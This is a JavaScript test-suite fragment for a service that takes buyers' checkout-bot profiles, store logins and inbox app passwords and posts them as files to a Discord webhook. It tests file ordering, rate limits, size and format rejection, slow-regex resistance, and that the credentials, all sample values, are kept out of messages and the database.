    const batch = await iSubmit([iFile("Target", "target", ["Gina Send1"])], { interests: { target: ["1011407490", "88897898"] } });
    const skuOf = (fs) => fs.filter((f) => f.name.endsWith("-skus.txt")).map((f) => [f.name.replace(/^[^-]+-/, ""), f.text, f.type]);
    assert.deepEqual(skuOf(mine.files), skuOf(batch.files));
    assert.deepEqual(mine.files.map((f) => f.name), ["zoe-target-shikari-skus.txt", "zoe-target-valor-skus.txt"]);
    assert.deepEqual(batch.files.filter((f) => f.name.endsWith("-skus.txt")).map((f) => f.name), ["gina-target-shikari-skus.txt", "gina-target-valor-skus.txt"], "the batch's by its own Discord name");
    assert.equal(sendRow(ginaKey), null, "slot batches send their SKUs as before, and don't count here");
    // No name: the same.
    const b2 = webhookPosts.length;
    assert.equal((await sendI(zoeKey, { interests: { pokemoncenter: ["100-10002"] } })).status, 200);
    const m2 = sendPosts(b2)[0];
    assert.equal(m2.content, `🎯 **@zoe** sent their Interests: Pokémon Center 1\n-# license …${zoeKey.slice(-4)}`);
    assert.deepEqual(m2.files.map((f) => [f.name, f.text]), [["zoe-pokemon-center-shikari-skus.txt", "100-10002"], ["zoe-pokemon-center-valor-skus.txt", "100-10002"]], "one SKU: no comma");
    // A name with markdown in it changes nothing for a Discord key.
    const b3 = webhookPosts.length, long = "Sam_*Sample*_" + "x".repeat(80);
    assert.equal((await sendI(zoeKey, { name: long, interests: { target: ["88897904"] } })).status, 200);
    const m3 = sendPosts(b3)[0];
    assert.equal(m3.content, "🎯 **@zoe** sent their Interests: Target 1" + zoeTail());
    assert.deepEqual(m3.files.map((f) => f.name), ["zoe-target-shikari-skus.txt", "zoe-target-valor-skus.txt"]);
    // A key made by hand has no Discord name: the license, and nothing more to tell it by.
    const b4 = webhookPosts.length;
    const h = await sendI(GH_KEY, { interests: { target: ["88897899"] } });
    assert.equal(h.status, 200, JSON.stringify(h.body));
    const m4 = sendPosts(b4)[0];
    assert.equal(m4.content, "🎯 **license …KEY2** sent their Interests: Target 1");
    assert.deepEqual(m4.files.map((f) => [f.name, f.text]), [["license-KEY2-target-shikari-skus.txt", "88897899"], ["license-KEY2-target-valor-skus.txt", "88897899"]]);
    assert.deepEqual((await iGet(GH_KEY)).body.sent, { at: h.body.at, sig: sigOf({ target: ["88897899"] }) }, "each license its own");
    // With a name typed: that name, markdown shown as typed and 60 characters at most, as a batch's, the license under it.
    const b5 = webhookPosts.length;
    assert.equal((await sendI(GH_KEY, { name: long, interests: { target: ["88897904"] } })).status, 200);
    const m5 = sendPosts(b5)[0];
    assert.equal(m5.content, "🎯 **Sam\\_\\*Sample\\*\\_" + "x".repeat(47) + "** sent their Interests: Target 1\n-# license …KEY2");
    assert.deepEqual(m5.files.map((f) => f.name), ["Sam-Sample-" + "x".repeat(19) + "-target-shikari-skus.txt", "Sam-Sample-" + "x".repeat(19) + "-target-valor-skus.txt"]);
    assert.equal(sendRow(zoeKey).n, 5);
    zoeLast = (await iGet(zoeKey)).body.sent;
    assert.equal(zoeLast.sig, sigOf({ target: ["88897904"] }));
  });
  await test("interests send: nothing ticked, or nothing the list has, posts once that the picks were cleared, with no file", async () => {
    const before = webhookPosts.length;
    const r = await sendI(zoeKey, { name: "Zoë Sample", interests: { target: [], pokemoncenter: [] } });
    assert.equal(r.status, 200, JSON.stringify(r.body));
    assert.deepEqual(r.body, { ok: true, at: r.body.at, counts: {}, sig: sigOf({}) });
    assert.equal(r.body.sig, createHash("sha256").update("{}").digest("hex").slice(0, 16));
    const posts = sendPosts(before);
    assert.equal(posts.length, 1);
    assert.equal(posts[0].content, `🎯 **@zoe** cleared their Interests: no products picked${zoeTail()}`);
    assert.deepEqual(posts[0].files, [], "no file");
    zoeLast = { at: r.body.at, sig: r.body.sig };
    // `interests` that isn't right, or names only SKUs and stores the list doesn't have, is none ticked: the same again.
    for (const interests of [undefined, null, "nope", [["target", ["88897899"]]], { target: "88897899" }, { target: [null, {}, ["88897899"], "8 8"] },
      { target: ["99999999"], walmart: ["88897899"] }, { pokemoncenter: ["88897899"] }]) {
      const s = await sendI(zoeKey, { name: "Zoë Sample", ...(interests === undefined ? {} : { interests }) });
      assert.deepEqual([s.status, s.body], [200, { ok: true, same: true, at: zoeLast.at, sig: zoeLast.sig }], JSON.stringify(interests));
    }
    assert.equal(webhookPosts.length, before + 1, "posted once");
    assert.deepEqual((await iGet(zoeKey)).body.sent, zoeLast);
  });
  await test("interests send: a body that isn't an object is refused (400), one over 32 KB too (413), and nothing is posted; one under it goes", async () => {
    const before = webhookPosts.length, row = sendRow(zoeKey);
    for (const body of ["not json", '{"interests":', "[1,2]", "null", '"text"', "42"]) {
      const r = await sendI(zoeKey, body);
      assert.deepEqual([r.status, r.body, r.cc], [400, { error: "bad request" }, "no-store"], body);
    }
    const big = await sendI(zoeKey, { interests: { target: ["88897899"] }, pad: "x".repeat(32 * 1024) });
    assert.deepEqual([big.status, big.body, big.cc], [413, { error: "too large" }, "no-store"]);
    assert.equal(webhookPosts.length, before, "nothing posted");
    assert.deepEqual(sendRow(zoeKey), row, "nor counted");
    const under = await sendI(zoeKey, { name: "Zoë Sample", interests: { target: ["88897898"] }, pad: "x".repeat(32 * 1024 - 200) });
    assert.equal(under.status, 200, JSON.stringify(under.body));
    assert.deepEqual(under.body.counts, { target: 1 });
    assert.equal(sendPosts(before).length, 1);
    zoeLast = { at: under.body.at, sig: under.body.sig };
  });
  await test("interests send: a post Discord refuses is a 502 that records nothing, so the same picks post when sent again", async () => {
    const row = sendRow(zoeKey), before = webhookPosts.length;
    webhookFail.push(500);
    const r = await sendI(zoeKey, { name: "Zoë Sample", interests: { target: ["1011407490"] } });
    assert.deepEqual([r.status, r.body, r.cc], [502, { error: "discord" }, "no-store"]);
    assert.equal(webhookPosts.length, before, "nothing posted");
    assert.deepEqual(sendRow(zoeKey), row, "nothing recorded: not counted, and what went last is as it was");
    assert.deepEqual((await iGet(zoeKey)).body.sent, zoeLast);
    const again = await sendI(zoeKey, { name: "Zoë Sample", interests: { target: ["1011407490"] } });
    assert.equal(again.status, 200, JSON.stringify(again.body)); assert.equal(again.body.same, undefined, "not the same: it never went");
    assert.equal(sendPosts(before).length, 1);
    assert.equal(sendRow(zoeKey).n, row.n + 1);
    zoeLast = { at: again.body.at, sig: again.body.sig };
    // A license whose first send fails is left with no row at all.
    const fresh = VAULT_KEYS[1];
    webhookFail.push(500);
    assert.deepEqual((await sendI(fresh, { interests: { target: ["88897899"] } })).status, 502);
    assert.equal(sendRow(fresh), null);
    assert.equal((await iGet(fresh)).body.sent, null, "never sent");
  });
  await test("interests send: 20 posts a day per license; past that 429 and nothing posted, also sent at once; the same picks still answer; a new day starts over", async () => {
    // One at a time, picks that differ from the last post's each time, up to 18 today.
    const sets = [["88897899"], ["88897898"], ["88897904"], ["88897899", "88897898"], ["88897898", "1011407490"], ["1011407490"]];
    let i = 0;
    const next = () => ({ name: "Zoë Sample", interests: { target: sets[i++ % sets.length] } });
    for (let n = sendRow(zoeKey).n; n < 18; n++) {
      const r = await sendI(zoeKey, next());
      assert.equal(r.status, 200, JSON.stringify(r.body)); assert.equal(r.body.same, undefined);
    }
    assert.equal(sendRow(zoeKey).n, 18);
    // Five at once, none of them picks posted before: two go, to 20, and three are refused.
    const five = [["88897904", "88897899"], ["88897904", "88897898"], ["88897904", "1011407490"], ["88897899", "1011407490"], ["88897899", "88897898", "1011407490"]];
    const before = webhookPosts.length;
    const at = await Promise.all(five.map((t) => sendI(zoeKey, { name: "Zoë Sample", interests: { target: t } })));
    assert.deepEqual(at.map((r) => r.status).sort(), [200, 200, 429, 429, 429], JSON.stringify(at.map((r) => r.body)));
    for (const r of at.filter((x) => x.status === 429)) assert.deepEqual([r.body, r.cc], [{ error: "limit", limit: 20 }, "no-store"]);
    assert.equal(sendPosts(before).length, 2, "two posted");
    assert.equal(sendRow(zoeKey).n, 20);
    // At the limit, the last post's picks still answer the same; any others are refused.
    const sent = (await iGet(zoeKey)).body.sent;
    const last = five.map((t) => TGT.filter((x) => t.includes(x))).find((t) => sigOf({ target: t }) === sent.sig);
    assert.ok(last, "the last post's picks are one of the two that went");
    assert.ok(at.some((r) => r.status === 200 && r.body.at === sent.at && r.body.sig === sent.sig));
    const same = await sendI(zoeKey, { interests: { target: last } });
    assert.deepEqual([same.status, same.body], [200, { ok: true, same: true, at: sent.at, sig: sent.sig }]);
    const over = await sendI(zoeKey, next());
    assert.deepEqual([over.status, over.body], [429, { error: "limit", limit: 20 }]);
    assert.equal(webhookPosts.length, before + 2, "nothing more posted");
    const held = sendRow(zoeKey);
    assert.deepEqual(held, { day: held.day, n: 20, last_at: sent.at, last_sig: sent.sig });
    // Another license isn't held back by it.
    assert.equal((await sendI(GH_KEY, { interests: { target: ["88897898"] } })).status, 200);
    // The next day (UTC) counts from nothing again.
    sqlRun(`UPDATE interest_sends SET day = '${utcDay(Date.now() - 86400000)}' WHERE key_hash = '${hashOf(zoeKey)}'`);
    const t0 = Date.now(), fresh = await sendI(zoeKey, next());
    assert.equal(fresh.status, 200, JSON.stringify(fresh.body));
    const row = sendRow(zoeKey);
    assert.deepEqual([row.n, row.last_at, row.last_sig], [1, fresh.body.at, fresh.body.sig]);
    assert.ok([utcDay(t0), utcDay(Date.now())].includes(row.day), row.day);
  });

  console.log("\nInbox access with Submit (page 1.9.147, 2026-11-13)");
  // A store's slots on the buyer's own accounts bring their inboxes' access, one email:app password line per inbox (kind
  // "imap"), posted as <buyer>-<store>-imap.txt after the store's logins file, or its Shikari CSV when there's none (the
  // owner: "during submission only", "email - apppassword format", "same where all the slots go"). Sample addresses and
  // app passwords only.
  let yuriKey;
  const Y_PW = ["ysmplqwkzjvmnbtx", "ysmp-lqwk-zjvm-nbtx", "Yuri Sample Inbox Pw 3", "yuri:sample:pw:4"];
  const yFile = (store, storeKey, names, kind = "profiles", text) => kind === "profiles"
    ? { store, storeKey, kind, text: slotCsv(names.map((n) => slotRow(n, `${n.split(" ")[1].toLowerCase()}.${storeKey}@example.com`))), assigned: 0 }
    : { store, storeKey: kind === "logins" ? undefined : storeKey, kind, text };
  // `key` in extra sends it with another license (the Costco tests below, so this one stays under 30 batches an hour).
  const ySend = (files, { key = yuriKey, ...extra } = {}) => fetchOnce(BASE + "/submissions", { method: "POST", headers: { authorization: "Bearer " + key, "content-type": "application/json" },
    body: JSON.stringify({ files, name: "Yuri", slots: files.filter((f) => f.kind === "profiles").reduce((n, f) => n + f.text.split("\r\n").length - 1, 0) || 1, batch: "imap" + rid(), ...extra }) });
  const ySubmit = async (files, extra = {}) => {
    const before = webhookPosts.length;
    const r = await ySend(files, extra);
    assert.equal(r.status, 200, await r.clone().text());
    const posts = webhookPosts.slice(before).filter((m) => m.content.startsWith("📦") || m.content.startsWith("-# More files"));
    return { d: await r.json(), posts, files: posts.flatMap((m) => m.files) };
  };
  const tgtLogins = "one.target@example.com:Store-Pw-1\r\ntwo.target@example.com:Store-Pw-2";
  const tgtImap = `inbox.one@example.com:${Y_PW[0]}\r\ninbox.two@example.com:${Y_PW[2]}`;
  const pcImap = `pc.inbox@example.com:${Y_PW[1]}`;
  const yBatches = [];
  await test("inbox access: a license for these tests", async () => { yuriKey = await newKey("yuri"); });
  await test("inbox access: Target's goes right after its logins, Pokémon Center's after its Shikari CSV, each before the store's SKUs, as sent", async () => {
    // Sent in another order than it goes out: the inbox file before the logins file, and an old Pokémon Center logins file
    // (an older page's data) that isn't posted.
    const files = [yFile("Target", "target", ["Yuri One", "Yuri Two", "Yuri Three"]), yFile("Target", "target", null, "imap", tgtImap), yFile("Target", "target", null, "logins", tgtLogins),
      yFile("Pokémon Center", "pokemoncenter", ["Yuri Four"]), { store: "Pokémon Center", kind: "logins", text: `four.pc@example.com:${Y_PW[3]}` }, yFile("Pokémon Center", "pokemoncenter", null, "imap", pcImap)];
    const s = await ySubmit(files, { interests: { target: ["88897898"], pokemoncenter: ["100-10001"] }, stores: [{ name: "Target", n: 3 }, { name: "Pokémon Center", n: 1 }] });
    yBatches.push(s.d.id);
    assert.equal(s.posts.length, 2, "11 files: two messages");
    assert.deepEqual(s.files.map((f) => f.name), ["yuri-target-aycd.json", "yuri-target-shikari.csv", "yuri-target-logins.txt", "yuri-target-imap.txt", "yuri-target-shikari-skus.txt",
      "yuri-target-valor-skus.txt", "yuri-pokemon-center-aycd.json", "yuri-pokemon-center-shikari.csv", "yuri-pokemon-center-imap.txt", "yuri-pokemon-center-shikari-skus.txt",
      "yuri-pokemon-center-valor-skus.txt"]);
    const im = s.files.filter((f) => f.name.endsWith("-imap.txt"));
    assert.deepEqual(im.map((f) => f.text), [tgtImap, pcImap], "exactly as sent");
    assert.ok(im.every((f) => /^text\/plain/.test(f.type)));
    assert.ok(!s.files.some((f) => f.text.includes(Y_PW[3])), "Pokémon Center's logins file still goes nowhere");
    const m = s.posts[0].content;
    assert.ok(m.includes("\n-# Per store: its profiles for AYCD (.json) and Shikari (.csv), with its logins (email:password, .txt) in the same order (none for Pokémon Center), and the inbox access for its slots on the buyer's own accounts (email:app password, .txt).\n⏳ **Pending your approval** · [Approve or decline]("), m);
    for (const x of [...Y_PW, "inbox.one@example.com", "pc.inbox@example.com"]) assert.ok(!m.includes(x), "never in the message: " + x);
    assert.deepEqual(s.d.skus, { target: 1, pokemoncenter: 1 });
    // The review page shows the message's text, never the file.
    const page = await (await fetchOnce(approveLink(m))).text();
    assert.match(page, /4 slots from Yuri/);
    for (const x of [...Y_PW, "inbox.one@example.com", "pc.inbox@example.com"]) assert.ok(!page.includes(x), "never on the review page: " + x);
  });
  await test("inbox access: Pokémon Center alone gets one with no logins file; a batch without any says nothing of it", async () => {
    const pc = await ySubmit([yFile("Pokémon Center", "pokemoncenter", ["Yuri Five"]), yFile("Pokémon Center", "pokemoncenter", null, "imap", pcImap)], { stores: [{ name: "Pokémon Center", n: 1 }] });
    yBatches.push(pc.d.id);
    assert.deepEqual(pc.files.map((f) => f.name), ["yuri-pokemon-center-aycd.json", "yuri-pokemon-center-shikari.csv", "yuri-pokemon-center-imap.txt"]);
    assert.ok(pc.posts[0].content.includes("\n-# Per store: its profiles for AYCD (.json) and Shikari (.csv), and the inbox access for its slots on the buyer's own accounts (email:app password, .txt).\n"), pc.posts[0].content);
    const none = await ySubmit([yFile("Target", "target", ["Yuri Six"]), yFile("Target", "target", null, "logins", "six.target@example.com:Store-Pw-6")], { stores: [{ name: "Target", n: 1 }] });
    assert.deepEqual(none.files.map((f) => f.name), ["yuri-target-aycd.json", "yuri-target-shikari.csv", "yuri-target-logins.txt"]);
    assert.ok(none.posts[0].content.includes("\n-# Per store: its profiles for AYCD (.json) and Shikari (.csv), with its logins (email:password, .txt) in the same order.\n"), none.posts[0].content);
  });
  await test("inbox access: a password with colons and spaces, and a line break at the end, are fine", async () => {
    const text = `inbox.one@example.com:${Y_PW[3]}\r\ninbox.two@example.com:${Y_PW[2]}\r\n`;
    const s = await ySubmit([yFile("Target", "target", ["Yuri Seven", "Yuri Eight"]), yFile("Target", "target", null, "imap", text)]);
    yBatches.push(s.d.id);
    assert.deepEqual(s.files.filter((f) => f.name.endsWith("-imap.txt")).map((f) => f.text), [text]);
    // Several at the end too, CRLF or LF, and lines as long as they may be (an address of 254, a password of 200).
    const long = `${"a".repeat(242)}@example.com:${"p".repeat(200)}`, more = `${long}\r\ninbox.two@example.com:${Y_PW[2]}\n\r\n\n`;
    assert.equal(long.length, 455);
    const t = await ySubmit([yFile("Target", "target", ["Yuri Seven", "Yuri Eight"]), yFile("Target", "target", null, "imap", more)]);
    yBatches.push(t.d.id);
    assert.deepEqual(t.files.filter((f) => f.name.endsWith("-imap.txt")).map((f) => f.text), [more]);
  });
  await test("inbox access: a long text is refused at once, never read with a regex that backtracks (the review of 1.9.147)", async () => {
    // The first version stripped line breaks at the end with /(\r?\n)+$/ and read each line with one regex, both before
    // any length check: 160 KB of line breaks followed by a letter took 13 seconds, and a dotted domain with no colon 2
    // seconds per 100 KB, each refused batch unrecorded so it could be sent again at once.
    const tgt = yFile("Target", "target", ["Yuri Nine", "Yuri Ten"]);
    for (const [what, text] of [["line breaks, then a letter", "\n".repeat(400000) + "x"], ["CRLFs, then a letter", "\r\n".repeat(200000) + "x"],
      ["a dotted domain with no colon", "a@" + "a.".repeat(200000)], ["a long password", "a@b.co:" + " x".repeat(200000)],
      ["many short lines", "a@b.co:p\r\n".repeat(40000)]]) {
      const at = Date.now(), r = await ySend([tgt, yFile("Target", "target", null, "imap", text)]), ms = Date.now() - at;
      assert.equal(r.status, 400, what);
      assert.deepEqual(await r.json(), { error: "files" }, what);
      assert.ok(ms < 3000, `${what}: refused in ${ms} ms`);
    }
  });
  await test("inbox access: refused (400 files) with no store's profiles for it, two for a store, a line that isn't email:password, or more lines than the store's slots", async () => {
    const tgt = yFile("Target", "target", ["Yuri Nine", "Yuri Ten"]), im = (text, o = {}) => ({ ...yFile("Target", "target", null, "imap", text), ...o });
    const ok = `inbox.one@example.com:${Y_PW[0]}`;
    const cases = [
      [tgt, im(ok, { store: "Walmart", storeKey: "walmart" })], [tgt, im(ok, { storeKey: "pokemoncenter" })], [tgt, im(ok, { storeKey: undefined })],
      [tgt, im(ok), im(`inbox.two@example.com:${Y_PW[2]}`)], [tgt, im(ok), im(ok, { kind: "imaps" })],
      ...["inbox.one@example.com", "inbox.one@example.com:", "inbox.one@example.com: ", "not-an-email:pw", "in box@example.com:pw", "inbox@example:pw", ":pw",
        `${ok}\r\n\r\ninbox.two@example.com:pw`, "inbox.one@example.com:p\rw", "inbox.one@example.com:" + "x".repeat(201), "a".repeat(250) + "@example.com:pw",
        `${ok}\r\ninbox.two@example.com:pw\r\ninbox.three@example.com:pw`].map((t) => [tgt, im(t)]),
    ];
    for (const files of cases) {
      const before = webhookPosts.length;
      const r = await ySend(files);
      assert.equal(r.status, 400, JSON.stringify(files.map((f) => [f.kind, f.store, f.storeKey, f.text.slice(0, 40)])));
      assert.deepEqual(await r.json(), { error: "files" });
      assert.equal(webhookPosts.length, before, "nothing posted");
    }
    // Without a profiles file at all, as for any batch.
    assert.equal((await ySend([im(ok)])).status, 400);
  });
  await test("inbox access: with more than 10 files, each store's follows its other files into the next message, then its SKUs", async () => {
    const files = [];
    for (const [store, key, n] of [["Walmart", "walmart", "W"], ["Best Buy", "bestbuy", "B"], ["Target", "target", "T"]])
      files.push(yFile(store, key, [`Yuri ${n}1`]), yFile(store, key, null, "logins", `${n.toLowerCase()}1.${key}@example.com:Store-Pw`), yFile(store, key, null, "imap", `${n.toLowerCase()}.inbox@example.com:${Y_PW[0]}`));
    const s = await ySubmit(files, { interests: { target: ["88897898"] } });
    yBatches.push(s.d.id);
    assert.deepEqual(s.posts.map((m) => m.files.map((f) => f.name)), [
      ["yuri-walmart-aycd.json", "yuri-walmart-shikari.csv", "yuri-walmart-logins.txt", "yuri-walmart-imap.txt", "yuri-best-buy-aycd.json", "yuri-best-buy-shikari.csv",
        "yuri-best-buy-logins.txt", "yuri-best-buy-imap.txt", "yuri-target-aycd.json", "yuri-target-shikari.csv"],
      ["yuri-target-logins.txt", "yuri-target-imap.txt", "yuri-target-shikari-skus.txt", "yuri-target-valor-skus.txt"]]);
    assert.match(s.posts[1].content, /^-# More files for the batch from \*\*@yuri\*\* · license …\w{4} \(11–14 of 14\)\.$/);
    assert.deepEqual(s.files.filter((f) => f.name.endsWith("-imap.txt")).map((f) => f.text), ["w.inbox@example.com:" + Y_PW[0], "b.inbox@example.com:" + Y_PW[0], "t.inbox@example.com:" + Y_PW[0]]);
  });
  await test("inbox access: counted in the batch's bytes, and kept nowhere in the database", async () => {
    const base = [yFile("Target", "target", ["Yuri Eleven"]), yFile("Target", "target", null, "logins", "eleven.target@example.com:Store-Pw-11")];
    const text = `inbox.one@example.com:${Y_PW[0]}`;
    const a = await ySubmit(base), b = await ySubmit(base.concat(yFile("Target", "target", null, "imap", text)));
    yBatches.push(b.d.id);
    const subs = (await (await admin("/admin/submissions")).json()).submissions;
    const bytes = (id) => subs.find((x) => x.id === id).bytes;
    assert.equal(bytes(b.d.id) - bytes(a.d.id), text.length);
    // Every table, every row: no app password or inbox address sent above is in any of them.
    const tables = dbRows("SELECT name FROM sqlite_master WHERE type = 'table' AND name NOT LIKE 'sqlite_%' AND name NOT LIKE '_cf_%' AND name NOT LIKE 'd1_%'").map((x) => x.name);
    assert.ok(tables.includes("submissions") && tables.includes("submission_reviews"), tables.join(","));
    const dump = JSON.stringify(JSON.parse(d1Exec(["--command", tables.map((t) => `SELECT * FROM "${t}"`).join("; "), "--json"]).toString()).map((x) => x.results));
    for (const id of yBatches) assert.ok(dump.includes(id), "the dump has the batch " + id);
    for (const x of [...Y_PW, "inbox.one@example.com", "inbox.two@example.com", "pc.inbox@example.com", "w.inbox@example.com", "t.inbox@example.com"]) assert.ok(!dump.includes(x), "not kept: " + x);
  });

  console.log("\nCostco's slots as Stellar and Hayha (2026-11-18, Stellar 2026-12-12)");
  // The owner: "whenever someone submit costco, can you have it sent to my discord as hayha format?", then "keep aycd but you
  // can remove shikari format for costco submission". Costco's profiles go out as a HayhaAIO 2.0 file (.Hayha, JSON, as the
  // page's Export profiles → HayhaAIO 2.0 writes it) in the Shikari CSV's place; every other store as before. Then, on
  // 2026-12-12, with a Stellar export: "replace the json format with a format for stellar … for the bot to read the file":
  // Costco's AYCD list goes as a Stellar AIO profile list (as the page's Export profiles → StellarAIO writes it) in its place,
  // <buyer>-costco-profile-stellar.json. Sample data only.
  const coRows = [
    ["Sam C1", "Sam", "Sample", "sam.c1@example.com", "(512) 555-0101", "4111 1111 1111 1111", "07", "2031", "123", "1 Warehouse Way", "", "Austin", "TX", "78701", "US",
      "Sam", "Sample", "1 Warehouse Way", "", "Austin", "TX", "78701", "US"],
    ["Sam C2", "Sam", "Sample", "sam.c2@example.com", "+1 416-555-0199", "378282246310005", "3", "31", "1234", "1 Maple Rd", "", "Toronto", "Ontario", "M5V 2T6", "CA",
      "Pat", "Payer", "9 Bill Rd", "Suite 5", "Dallas", "TX", "75201", "US"],
  ];
  const coCsv = slotHead + "\r\n" + coRows.map((r) => r.map(cellT).join(",")).join("\r\n");
  const coLogins = "sam.c1@example.com:Costco-Pw-1\r\nsam.c2@example.com:Costco-Pw-2";
  const coImap = `sam.c1@example.com:${Y_PW[0]}\r\nsam.c2@example.com:${Y_PW[2]}`;
  // The page's own AYCD list for those rows (1.9.87+): its name on card, Only one checkout and billing-is-shipping go in Hayha's.
  const coPlace = (name, email, line1, line2, postCode, city, country, state) => ({ name, email, phone: "", line1, line2, line3: "", postCode, city, country, state });
  const coAycd = [
    { name: "Sam C1", notes: "", billingAddress: coPlace("Sam Sample", "sam.c1@example.com", "1 Warehouse Way", "", "78701", "Austin", "United States", "Texas"),
      shippingAddress: coPlace("Sam Sample", "sam.c1@example.com", "1 Warehouse Way", "", "78701", "Austin", "United States", "Texas"),
      paymentDetails: { nameOnCard: "Sam Q Sample", cardType: "Visa", cardNumber: "4111111111111111", cardExpMonth: "07", cardExpYear: "2031", cardCvv: "123" },
      sameBillingAndShippingAddress: true, onlyCheckoutOnce: true, matchNameOnCardAndAddress: false },
    { name: "Sam C2", notes: "", billingAddress: coPlace("Pat Payer", "sam.c2@example.com", "9 Bill Rd", "Suite 5", "75201", "Dallas", "United States", "Texas"),
      shippingAddress: coPlace("Sam Sample", "sam.c2@example.com", "1 Maple Rd", "", "M5V 2T6", "Toronto", "Canada", "Ontario"),
      paymentDetails: { nameOnCard: "Pat Payer", cardType: "Amex", cardNumber: "378282246310005", cardExpMonth: "03", cardExpYear: "2031", cardCvv: "1234" },
      sameBillingAndShippingAddress: false, onlyCheckoutOnce: false, matchNameOnCardAndAddress: true },
  ];
  // What Hayha gets, as toHayha writes it (the country written out, the state as {shortCode, name}, the phone's 10 digits and
  // the row's email on both addresses, expMonth "03", expYear a number), with the ids by shape and then swapped in order.
  const hh = (firstName, lastName, email, address, address2, country, shortCode, name, city, zipCode) =>
    ({ firstName, lastName, email, phone: email === "sam.c1@example.com" ? "5125550101" : "4165550199", address, address2, country, state: { shortCode, name }, city, zipCode });
  const coShip1 = hh("Sam", "Sample", "sam.c1@example.com", "1 Warehouse Way", "", "United States", "TX", "Texas", "Austin", "78701");
  const coShip2 = hh("Sam", "Sample", "sam.c2@example.com", "1 Maple Rd", "", "Canada", "ON", "Ontario", "Toronto", "M5V 2T6");
  const coBill2 = hh("Pat", "Payer", "sam.c2@example.com", "9 Bill Rd", "Suite 5", "United States", "TX", "Texas", "Dallas", "75201");
  const UU = (n) => "00000000-0000-4000-8000-" + String(n).padStart(12, "0");
  const coHayha = (holder1, once1) => JSON.stringify([
    { name: "Sam C1", shipping: coShip1, cardInfo: { cardNumber: "4111111111111111", holder: holder1, expMonth: "07", expYear: 2031, cvv: "123" }, oneCheckout: once1, sameAsBilling: true, billing: coShip1, groupId: UU(1), id: UU(2) },
    { name: "Sam C2", shipping: coShip2, cardInfo: { cardNumber: "378282246310005", holder: "Pat Payer", expMonth: "03", expYear: 2031, cvv: "1234" }, oneCheckout: false, sameAsBilling: false, billing: coBill2, groupId: UU(1), id: UU(3) },
  ], null, 2);
  // What Stellar gets, as toStellar writes it (the state and country as codes, the phone's 10 digits, billing written out,
  // the month "03" and the year "31", the card types Stellar's guide names), with the app's name on card and Only one checkout,
  // or (a page before 1.9.87) the billing name and none.
  const sa = (firstName, lastName, country, address, address2, state, city, zipcode) => ({ firstName, lastName, country, address, address2, state, city, zipcode });
  const coSt1 = sa("Sam", "Sample", "US", "1 Warehouse Way", "", "TX", "Austin", "78701"), coSt2 = sa("Sam", "Sample", "CA", "1 Maple Rd", "", "ON", "Toronto", "M5V 2T6");
  const coStB2 = sa("Pat", "Payer", "US", "9 Bill Rd", "Suite 5", "TX", "Dallas", "75201");
  const coStellar = (holder1, once1) => JSON.stringify([
    { profileName: "Sam C1", email: "sam.c1@example.com", phone: "5125550101", shipping: coSt1, billingAsShipping: true, oneCheckoutPerProfile: once1, billing: coSt1,
      payment: { cardName: holder1, cardType: "Visa", cardNumber: "4111111111111111", cardMonth: "07", cardYear: "31", cardCvv: "123" } },
    { profileName: "Sam C2", email: "sam.c2@example.com", phone: "4165550199", shipping: coSt2, billingAsShipping: false, oneCheckoutPerProfile: false, billing: coStB2,
      payment: { cardName: "Pat Payer", cardType: "Amex", cardNumber: "378282246310005", cardMonth: "03", cardYear: "31", cardCvv: "1234" } },
  ], null, 2);
  // What Valor gets, as toValor writes it (an object keyed by a UUID per profile, the key and the id; the country written out
  // and the code, the state written out, the phone 512-555-0100, an Amex number 4-6-5, the expiry MM/YY, the card type by its
  // number alone): the app's name on card and Only one checkout, or (a page before 1.9.87) the billing name and none.
  const va = (firstName, lastName, addressLine1, addressLine2, city, countryName, countryCode, state, zipCode) =>
    ({ firstName, lastName, addressLine1, addressLine2, city, countryName, countryCode, state, zipCode });
  const coVa1 = va("Sam", "Sample", "1 Warehouse Way", "", "Austin", "United States", "US", "Texas", "78701");
  const coVa2 = va("Sam", "Sample", "1 Maple Rd", "", "Toronto", "Canada", "CA", "Ontario", "M5V 2T6");
  const coVaB2 = va("Pat", "Payer", "9 Bill Rd", "Suite 5", "Dallas", "United States", "US", "Texas", "75201");
  const coValor = (holder1, once1) => JSON.stringify({
    [UU(1)]: { name: "Sam C1", email: "sam.c1@example.com", phoneNumber: "512-555-0101", billingSameAsShipping: true, oneCheckout: once1, quickTask: false,
      card: { holder: holder1, number: "4111 1111 1111 1111", expiration: "07/31", cvv: "123", type: "visa" }, shipping: coVa1, billing: coVa1, id: UU(1), totalSpent: 0 },
    [UU(2)]: { name: "Sam C2", email: "sam.c2@example.com", phoneNumber: "416-555-0199", billingSameAsShipping: false, oneCheckout: false, quickTask: false,
      card: { holder: "Pat Payer", number: "3782 822463 10005", expiration: "03/31", cvv: "1234", type: "amex" }, shipping: coVa2, billing: coVaB2, id: UU(2), totalSpent: 0 },
  }, null, 2);
  const V4 = /^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/;
  // A .Hayha file's text with its ids checked (one groupId for the batch's profiles, a new id each) and swapped for UU(1), UU(2)…
  const hayhaFixed = (text) => {
    const list = JSON.parse(text);
    assert.ok(list.every((x) => V4.test(x.groupId) && V4.test(x.id)), "v4 UUIDs");
    assert.equal(new Set(list.map((x) => x.groupId)).size, 1, "one Hayha group for the batch");
    assert.equal(new Set(list.map((x) => x.id)).size, list.length, "an id each");
    assert.ok(!list.some((x) => x.id === x.groupId));
    const ids = [list[0].groupId, ...list.map((x) => x.id)];
    return ids.reduce((t, id, i) => t.split(id).join(UU(i + 1)), text);
  };
  // A Valor file's text (an object keyed by a UUID per profile, the key and the id the same) with its ids swapped for UU(1)…
  const valorFixed = (text) => {
    const obj = JSON.parse(text), keys = Object.keys(obj);
    assert.ok(keys.every((k) => V4.test(k) && obj[k].id === k), "each key is a v4 UUID and its profile's id");
    return keys.reduce((t, k, i) => t.split(k).join(UU(i + 1)), text);
  };
  const coFile = (kind, text, o = {}) => ({ store: "Costco", storeKey: "costco", kind, text, ...o });
  // Costco's logins file since 2026-11-19 (costcoLogins): email:::password:::imap email:::app password a line; from a page
  // before 1.9.159 its email:password lines take their inbox from the imap file it sent, which isn't posted.
  const coLogins4 = `sam.c1@example.com:::Costco-Pw-1:::sam.c1@example.com:::${Y_PW[0]}\r\nsam.c2@example.com:::Costco-Pw-2:::sam.c2@example.com:::${Y_PW[2]}`;
  const CO_LINE = "email:::password:::imap email:::app password";
  await test("Costco: a batch with Target and Costco slots posts Target's AYCD, Shikari, logins and inbox access, then Costco's Stellar, Hayha and logins (with its inbox access)", async () => {
